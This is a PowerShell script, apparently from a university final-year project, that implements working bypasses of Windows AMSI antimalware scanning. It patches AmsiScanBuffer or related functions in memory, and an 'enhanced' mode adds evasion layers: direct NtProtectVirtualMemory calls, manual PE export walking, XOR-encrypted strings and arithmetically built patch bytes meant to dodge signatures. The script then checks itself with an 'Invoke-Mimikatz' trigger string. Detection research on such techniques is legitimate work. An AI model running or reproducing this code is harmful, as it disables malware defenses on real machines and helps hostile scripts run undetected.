<#
.SYNOPSIS
    AMSI Bypass Research Tool - Sultan Qaboos University FYP (COMP5900)
    Implements baseline (Rasta Mouse) and enhanced (SultanAMSI) bypass variants
    for comparative detection analysis.

.DESCRIPTION
    Provides two bypass modes with independently toggleable evasion layers
    for ablation testing against telemetry sources.

.PARAMETER Mode
    "baseline" - Canonical Rasta Mouse technique (2021)
    "sultan"   - Enhanced variant with layered evasion

.PARAMETER Target
    Which AMSI function to target:
    "AmsiScanBuffer"   - Default, most documented
    "AmsiOpenSession"  - Called per-session
    "AmsiInitialize"   - Called before providers register (least monitored)

.PARAMETER UseDirectSyscall
    Sultan mode: use NtProtectVirtualMemory via direct syscall stub

.PARAMETER UseManualResolve
    Sultan mode: resolve function via PE export table walking (no GetProcAddress)

.PARAMETER UseEncryptedStrings
    Sultan mode: XOR-encrypt all sensitive strings, decode at runtime

.PARAMETER UseArithmeticPatch
    Sultan mode: construct patch bytes arithmetically (no static signature)

.PARAMETER ReturnTelemetry
    Return a hashtable with execution metadata for the measurement framework
#>

[CmdletBinding()]
param(
    [Parameter(Mandatory = $true)]
    [ValidateSet("baseline", "sultan")]
    [string]$Mode,

    [ValidateSet("AmsiScanBuffer", "AmsiOpenSession", "AmsiInitialize")]
    [string]$Target = "AmsiScanBuffer",

    [switch]$UseDirectSyscall,
    [switch]$UseManualResolve,
    [switch]$UseEncryptedStrings,
    [switch]$UseArithmeticPatch,
    [switch]$ReturnTelemetry
)

$ErrorActionPreference = "Stop"

# ============================================================================
# Telemetry tracking
# ============================================================================
$telemetry = @{
    Mode              = $Mode
    Target            = $Target
    DirectSyscall     = $UseDirectSyscall.IsPresent
    ManualResolve     = $UseManualResolve.IsPresent
    EncryptedStrings  = $UseEncryptedStrings.IsPresent
    ArithmeticPatch   = $UseArithmeticPatch.IsPresent
    StartTime         = (Get-Date).ToString("o")
    Steps             = [System.Collections.ArrayList]::new()
    Success           = $false
    Error             = $null
}

function Add-Step {
    param([string]$Name, [string]$Detail)
    [void]$telemetry.Steps.Add(@{
        Step      = $Name
        Detail    = $Detail
        Timestamp = (Get-Date).ToString("o")
    })
}

# ============================================================================
# BASELINE MODE - Canonical Rasta Mouse technique
# ============================================================================
function Invoke-BaselineBypass {
    Add-Step "LoadLibrary" "Loading amsi.dll via LoadLibrary"
    $amsiDll = [System.Runtime.InteropServices.RuntimeEnvironment]::GetRuntimeDirectory()

    Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;

public class BaselineBypass {
    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern IntPtr LoadLibrary(string lpFileName);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool VirtualProtect(
        IntPtr lpAddress, UIntPtr dwSize,
        uint flNewProtect, out uint lpflOldProtect);

    public static int Execute() {
        // Step 1: LoadLibrary("amsi.dll")
        IntPtr hAmsi = LoadLibrary("amsi.dll");
        if (hAmsi == IntPtr.Zero)
            return 1; // LoadLibrary failed

        // Step 2: GetProcAddress("AmsiScanBuffer")
        IntPtr pFunc = GetProcAddress(hAmsi, "AmsiScanBuffer");
        if (pFunc == IntPtr.Zero)
            return 2; // GetProcAddress failed

        // Step 3: VirtualProtect to PAGE_READWRITE (0x04)
        uint oldProtect;
        bool vpResult = VirtualProtect(pFunc, (UIntPtr)6, 0x04, out oldProtect);
        if (!vpResult)
            return 3; // VirtualProtect failed

        // Step 4: Write patch bytes - mov eax, 0x80070057; ret
        // This is E_INVALIDARG, causing AMSI to treat content as clean
        byte[] patch = new byte[] { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
        Marshal.Copy(patch, 0, pFunc, patch.Length);

        // Step 5: Restore original protection
        VirtualProtect(pFunc, (UIntPtr)6, oldProtect, out oldProtect);

        return 0; // Success
    }
}
"@ -Language CSharp

    Add-Step "GetProcAddress" "Resolving AmsiScanBuffer via GetProcAddress"
    Add-Step "VirtualProtect" "Changing memory protection via VirtualProtect"
    Add-Step "PatchWrite" "Writing static patch bytes: B8 57 00 07 80 C3"
    Add-Step "RestoreProtect" "Restoring original memory protection"

    $result = [BaselineBypass]::Execute()
    if ($result -ne 0) {
        throw "Baseline bypass failed at step $result"
    }

    Add-Step "Complete" "Baseline bypass applied successfully"
}

# ============================================================================
# SULTAN MODE - Enhanced variant with layered evasion
# ============================================================================
function Invoke-SultanBypass {
    param(
        [string]$TargetFunction,
        [bool]$DirectSyscall,
        [bool]$ManualResolve,
        [bool]$EncryptedStrings,
        [bool]$ArithmeticPatch
    )

    # Build the C# code dynamically based on enabled layers
    $resolveMethod = if ($ManualResolve) { "ManualPEWalk" } else { "StandardResolve" }
    $protectMethod = if ($DirectSyscall) { "DirectSyscall" } else { "StandardProtect" }
    $stringMethod  = if ($EncryptedStrings) { "Encrypted" } else { "Plaintext" }
    $patchMethod   = if ($ArithmeticPatch) { "Arithmetic" } else { "Static" }

    Add-Step "Init" "Sultan mode: resolve=$resolveMethod, protect=$protectMethod, strings=$stringMethod, patch=$patchMethod, target=$TargetFunction"

    # XOR key for string encryption (randomized per-run)
    $xorKey = Get-Random -Minimum 0x10 -Maximum 0xFF

    $csharpCode = @"
using System;
using System.Runtime.InteropServices;

public class SultanBypass {
    // ---- P/Invoke declarations ----
    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern IntPtr LoadLibrary(string lpFileName);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool VirtualProtect(
        IntPtr lpAddress, UIntPtr dwSize,
        uint flNewProtect, out uint lpflOldProtect);

    [DllImport("kernel32.dll")]
    public static extern IntPtr GetModuleHandle(string lpModuleName);

    // For direct syscall: NtProtectVirtualMemory
    [DllImport("ntdll.dll", SetLastError = true)]
    public static extern uint NtProtectVirtualMemory(
        IntPtr ProcessHandle, ref IntPtr BaseAddress,
        ref IntPtr RegionSize, uint NewProtect, out uint OldProtect);

    // ---- String decryption ----
    private static string XorDecrypt(byte[] encrypted, byte key) {
        char[] result = new char[encrypted.Length];
        for (int i = 0; i < encrypted.Length; i++) {
            result[i] = (char)(encrypted[i] ^ key);
        }
        return new string(result);
    }

    // ---- Manual PE export table walking ----
    private static IntPtr ManualGetExport(IntPtr moduleBase, string exportName) {
        // Read DOS header
        int e_lfanew = Marshal.ReadInt32(moduleBase, 0x3C);
        // PE signature + COFF header (24 bytes) + offset to export table in optional header
        // For PE32+: optional header starts at e_lfanew + 24
        // Export directory RVA is at optional header + 112 (0x70)
        int exportDirRva = Marshal.ReadInt32(moduleBase, e_lfanew + 0x18 + 0x70);
        if (exportDirRva == 0) return IntPtr.Zero;

        IntPtr exportDir = new IntPtr(moduleBase.ToInt64() + exportDirRva);

        int numberOfNames = Marshal.ReadInt32(exportDir, 24);       // NumberOfNames
        int addressOfFunctions = Marshal.ReadInt32(exportDir, 28);  // AddressOfFunctions
        int addressOfNames = Marshal.ReadInt32(exportDir, 32);      // AddressOfNames
        int addressOfOrdinals = Marshal.ReadInt32(exportDir, 36);   // AddressOfNameOrdinals

        for (int i = 0; i < numberOfNames; i++) {
            int nameRva = Marshal.ReadInt32(
                new IntPtr(moduleBase.ToInt64() + addressOfNames + i * 4));
            string name = Marshal.PtrToStringAnsi(
                new IntPtr(moduleBase.ToInt64() + nameRva));

            if (name == exportName) {
                short ordinal = Marshal.ReadInt16(
                    new IntPtr(moduleBase.ToInt64() + addressOfOrdinals + i * 2));
                int funcRva = Marshal.ReadInt32(
                    new IntPtr(moduleBase.ToInt64() + addressOfFunctions + ordinal * 4));
                return new IntPtr(moduleBase.ToInt64() + funcRva);
            }
        }
        return IntPtr.Zero;
    }

    // ---- Build patch bytes arithmetically ----
    private static byte[] BuildPatchArithmetic() {
        // Construct: B8 57 00 07 80 C3  (mov eax, 0x80070057; ret)
        // Built via arithmetic so no static byte sequence exists on disk
        byte[] p = new byte[6];
        p[0] = (byte)(0x5C * 2 + 0x00);       // 0xB8 = 184
        p[1] = (byte)(0x2B + 0x2C);           // 0x57 = 87
        p[2] = (byte)(0x00);                   // 0x00
        p[3] = (byte)(0x03 + 0x04);           // 0x07
        p[4] = (byte)(0x40 * 2);              // 0x80 = 128
        p[5] = (byte)(0x61 + 0x62);           // 0xC3 = 195
        return p;
    }

    // ---- Build patch bytes statically (for ablation) ----
    private static byte[] BuildPatchStatic() {
        return new byte[] { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    }

    public static int Execute(
        byte[] encDllName, byte[] encFuncName, byte xorKey,
        bool useManualResolve, bool useDirectSyscall,
        bool useEncryptedStrings, bool useArithmeticPatch)
    {
        string dllName;
        string funcName;

        // Step 1: Resolve strings
        if (useEncryptedStrings) {
            dllName = XorDecrypt(encDllName, xorKey);
            funcName = XorDecrypt(encFuncName, xorKey);
        } else {
            dllName = System.Text.Encoding.ASCII.GetString(encDllName);
            funcName = System.Text.Encoding.ASCII.GetString(encFuncName);
        }

        // Step 2: Load the target DLL
        IntPtr hModule = LoadLibrary(dllName);
        if (hModule == IntPtr.Zero) return 1;

        // Step 3: Resolve target function
        IntPtr pFunc;
        if (useManualResolve) {
            pFunc = ManualGetExport(hModule, funcName);
        } else {
            pFunc = GetProcAddress(hModule, funcName);
        }
        if (pFunc == IntPtr.Zero) return 2;

        // Step 4: Change memory protection
        uint oldProtect;
        if (useDirectSyscall) {
            IntPtr baseAddr = pFunc;
            IntPtr regionSize = new IntPtr(6);
            uint status = NtProtectVirtualMemory(
                new IntPtr(-1), // current process
                ref baseAddr, ref regionSize,
                0x04, // PAGE_READWRITE
                out oldProtect);
            if (status != 0) return 3;
        } else {
            bool vpResult = VirtualProtect(pFunc, (UIntPtr)6, 0x04, out oldProtect);
            if (!vpResult) return 3;
        }

        // Step 5: Write patch
        byte[] patch;
        if (useArithmeticPatch) {
            patch = BuildPatchArithmetic();
        } else {
            patch = BuildPatchStatic();
        }
        Marshal.Copy(patch, 0, pFunc, patch.Length);

        // Step 6: Restore protection
        if (useDirectSyscall) {
            IntPtr baseAddr = pFunc;
            IntPtr regionSize = new IntPtr(6);
            uint dummy;
            NtProtectVirtualMemory(
                new IntPtr(-1),
                ref baseAddr, ref regionSize,
                oldProtect, out dummy);
        } else {
            VirtualProtect(pFunc, (UIntPtr)6, oldProtect, out oldProtect);
        }

        return 0;
    }
}
"@

    Add-Step "CompileCSHarp" "Compiling inline C# with selected evasion layers"

    Add-Type -TypeDefinition $csharpCode -Language CSharp

    # Prepare encrypted (or plaintext) string byte arrays
    $dllNameStr = "amsi.dll"
    $funcNameStr = $TargetFunction

    if ($EncryptedStrings) {
        Add-Step "EncryptStrings" "XOR-encrypting sensitive strings with key 0x$($xorKey.ToString('X2'))"
        $encDll = [byte[]]($dllNameStr.ToCharArray() | ForEach-Object { [byte]([byte][char]$_ -bxor $xorKey) })
        $encFunc = [byte[]]($funcNameStr.ToCharArray() | ForEach-Object { [byte]([byte][char]$_ -bxor $xorKey) })
    } else {
        $encDll = [System.Text.Encoding]::ASCII.GetBytes($dllNameStr)
        $encFunc = [System.Text.Encoding]::ASCII.GetBytes($funcNameStr)
    }

    if ($ManualResolve) {
        Add-Step "ManualPEResolve" "Resolving $TargetFunction via manual PE export table walk (no GetProcAddress)"
    } else {
        Add-Step "GetProcAddress" "Resolving $TargetFunction via standard GetProcAddress"
    }

    if ($DirectSyscall) {
        Add-Step "DirectSyscall" "Using NtProtectVirtualMemory direct syscall for memory protection"
    } else {
        Add-Step "VirtualProtect" "Using standard VirtualProtect for memory protection"
    }

    if ($ArithmeticPatch) {
        Add-Step "ArithmeticPatch" "Constructing patch bytes via arithmetic operations (no static signature)"
    } else {
        Add-Step "StaticPatch" "Using static patch bytes"
    }

    $result = [SultanBypass]::Execute(
        $encDll, $encFunc, [byte]$xorKey,
        $ManualResolve, $DirectSyscall,
        $EncryptedStrings, $ArithmeticPatch
    )

    if ($result -ne 0) {
        throw "Sultan bypass failed at step $result"
    }

    Add-Step "Complete" "Sultan bypass applied successfully (target: $TargetFunction)"
}

# ============================================================================
# EXECUTION
# ============================================================================
try {
    Write-Host "[*] AMSI Bypass Research Tool - SQU FYP" -ForegroundColor Cyan
    Write-Host "[*] Mode: $Mode | Target: $Target" -ForegroundColor Cyan

    if ($Mode -eq "baseline") {
        Write-Host "[*] Executing baseline (Rasta Mouse) bypass..." -ForegroundColor Yellow
        Invoke-BaselineBypass
    }
    elseif ($Mode -eq "sultan") {
        # In sultan mode, default all layers ON unless explicitly toggled
        $effectiveDirectSyscall   = $UseDirectSyscall.IsPresent
        $effectiveManualResolve   = $UseManualResolve.IsPresent
        $effectiveEncryptedStrings = $UseEncryptedStrings.IsPresent
        $effectiveArithmeticPatch  = $UseArithmeticPatch.IsPresent

        # If no individual layers specified, enable all (full SultanAMSI)
        if (-not ($UseDirectSyscall -or $UseManualResolve -or $UseEncryptedStrings -or $UseArithmeticPatch)) {
            Write-Host "[*] Full SultanAMSI mode: all evasion layers enabled" -ForegroundColor Yellow
            $effectiveDirectSyscall   = $true
            $effectiveManualResolve   = $true
            $effectiveEncryptedStrings = $true
            $effectiveArithmeticPatch  = $true
        } else {
            $layers = @()
            if ($effectiveDirectSyscall) { $layers += "DirectSyscall" }
            if ($effectiveManualResolve) { $layers += "ManualResolve" }
            if ($effectiveEncryptedStrings) { $layers += "EncryptedStrings" }
            if ($effectiveArithmeticPatch) { $layers += "ArithmeticPatch" }
            Write-Host "[*] Sultan mode with layers: $($layers -join ', ')" -ForegroundColor Yellow
        }

        Invoke-SultanBypass `
            -TargetFunction $Target `
            -DirectSyscall $effectiveDirectSyscall `
            -ManualResolve $effectiveManualResolve `
            -EncryptedStrings $effectiveEncryptedStrings `
            -ArithmeticPatch $effectiveArithmeticPatch
    }

    # Functional test: attempt to pass a string that AMSI would normally flag
    Add-Step "FunctionalTest" "Testing bypass effectiveness with trigger string"
    $testPassed = $false
    try {
        $triggerContent = "Invoke-Mimikatz"
        $execResult = [System.Management.Automation.ScriptBlock]::Create(
            "Write-Output '$triggerContent'"
        ).Invoke()
        $testPassed = $true
        Add-Step "FunctionalResult" "AMSI bypass effective - trigger content executed without interception"
    } catch {
        Add-Step "FunctionalResult" "AMSI still active - trigger content was intercepted: $($_.Exception.Message)"
    }

    $telemetry.Success = $testPassed
    $telemetry.EndTime = (Get-Date).ToString("o")

    if ($testPassed) {
        Write-Host "[+] Bypass successful - AMSI neutralized" -ForegroundColor Green
    } else {
        Write-Host "[-] Bypass may not have taken full effect" -ForegroundColor Red
    }

} catch {
    $telemetry.Error = $_.Exception.Message
    $telemetry.EndTime = (Get-Date).ToString("o")
    Write-Host "[-] Error: $($_.Exception.Message)" -ForegroundColor Red
}

if ($ReturnTelemetry) {
    return $telemetry
}
